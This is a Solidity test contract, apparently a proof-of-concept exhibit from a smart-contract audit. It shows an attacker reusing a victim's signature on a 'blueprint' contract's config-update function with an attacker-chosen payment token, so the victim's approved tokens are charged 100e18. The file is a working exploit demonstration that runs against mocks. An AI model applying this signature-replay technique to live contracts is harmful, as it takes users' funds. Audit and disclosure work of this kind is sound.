// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9109_L06_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        address victim = vm.addr(0xA11CE);
        address attacker = address(0xB0B);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        MockERC20 tokenA = new MockERC20();
        _configure(address(tokenA));

        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        bytes32 pid = keccak256("L06-project");
        bytes32 requestID = _createDeployment(victim, pid, address(tokenA));

        string memory cfg = "updated-config";
        (bytes memory sig,) = generateSignature(pid, cfg, "app.crestal.network");

        uint256 beforeBal = mockToken.balanceOf(victim);
        uint256 beforeFee = mockToken.balanceOf(blueprint.feeCollectionWalletAddress());

        vm.prank(attacker);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), pid, requestID, cfg, sig);

        uint256 victimLoss = beforeBal - mockToken.balanceOf(victim);
        uint256 feeGain = mockToken.balanceOf(blueprint.feeCollectionWalletAddress()) - beforeFee;

        _impact("victim_loss", victimLoss);
        _impact("attacker_gain", 0);

        assertEq(victimLoss, 100e18, "victim not charged attacker-chosen token cost");
        assertEq(feeGain, 100e18, "fee wallet did not receive attacker-chosen cost");
    }

    function _configure(address tokenA) private {
        blueprint.addPaymentAddress(tokenA);
        blueprint.setCreateAgentTokenCost(tokenA, 0);
        blueprint.setUpdateCreateAgentTokenCost(tokenA, 0);

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function _createDeployment(address victim, bytes32 pid, address tokenA)
        private
        returns (bytes32 requestID)
    {
        vm.prank(victim);
        requestID = blueprint.createAgentWithToken(
            pid,
            "proposal",
            address(0x1234),
            "https://server",
            tokenA
        );
    }
}
